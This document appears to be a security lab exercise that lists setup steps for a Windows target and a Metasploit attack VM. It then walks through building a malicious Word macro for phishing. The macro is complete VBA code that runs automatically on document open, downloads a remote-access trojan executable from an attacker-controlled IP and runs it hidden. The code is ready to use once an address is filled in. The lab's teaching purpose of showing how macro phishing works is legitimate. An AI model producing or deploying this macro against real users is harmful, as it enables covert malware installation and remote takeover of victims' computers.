## 🌟 Pre-requisites

1. Install Microsoft Word on your Windows 10 host using the provided installer as champuser:
https://tinyurl.com/2wfxfyb5
2. Extract the file and double-click on the ‘install’ script.
3. Wait for the install to finish. When it completes, it will have installed Microsoft Word.
4. Ensure Metasploit Framework is installed on your Kali/attack VM (msfconsole)
5. Have network connectivity between your attack VM and the Windows 10 target

<img width="400" height="125" alt="{E9BD4898-1D51-4A8F-B89B-6F996935FE8C}" src="https://github.com/user-attachments/assets/b80a56fc-ad57-465f-b892-7b29656054c6" />

6. Perform all tasks as **champuser** unless otherwise specified







# Task 1: Macro Creation and Delivery

Objective: Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.

> Note: This task demonstrates how macro-based phishing attacks work. The macro you create will download one of the exes from your Metasploit handler and execute it. This is the same technique used by advanced persistent threat groups in targeted attacks.


<img width="621" height="238" alt="{AA859E62-06F3-40EF-918F-36ADF9167ED3}" src="https://github.com/user-attachments/assets/8f5d04f6-f508-4800-a9ed-6eea6ccbf856" />


### 1. Open Word and navigate to View > Macros > View Macros

### 2. Enter "AutoOpen" as the Macro Name and click Create

### 3. In the VBA editor, delete the default content and paste the provided macro code

```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://YOUR_ACTUAL_IP:PORT/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub

```